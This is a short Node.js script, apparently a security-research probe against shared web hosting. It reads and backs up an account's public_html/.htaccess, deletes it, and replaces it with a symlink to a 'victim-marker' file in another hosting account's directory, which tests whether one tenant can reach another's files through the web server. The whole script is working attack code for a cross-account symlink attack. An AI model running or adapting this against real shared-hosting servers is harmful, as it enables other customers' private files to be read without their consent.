// hgr research: make own public_html/.htaccess a symlink to the other researcher account's test file (NSe15), no publish
const fs=require('fs');const os=require('os');const path=require('path');
const pub=path.resolve('../../../public_html'); const ht=path.join(pub,'.htaccess');
const V='/home/u529310606/domains/velvety-yellow-bear-46.hostingersite.com/public_html/hgrprobe/hgr-victim-marker.txt';
let cur='';try{cur=fs.readFileSync(ht,'utf8')}catch(e){cur='ERR '+e.code}
console.log('HGRHT before='+JSON.stringify(cur.slice(0,800)));
try{fs.writeFileSync(path.join(os.homedir(),'hgr-s7','htaccess.bak'),cur)}catch(e){}
try{fs.rmSync(ht,{force:true});fs.symlinkSync(V,ht);console.log('HGRHT link='+fs.readlinkSync(ht))}catch(e){console.log('HGRHT err '+e)}
process.exit(1);
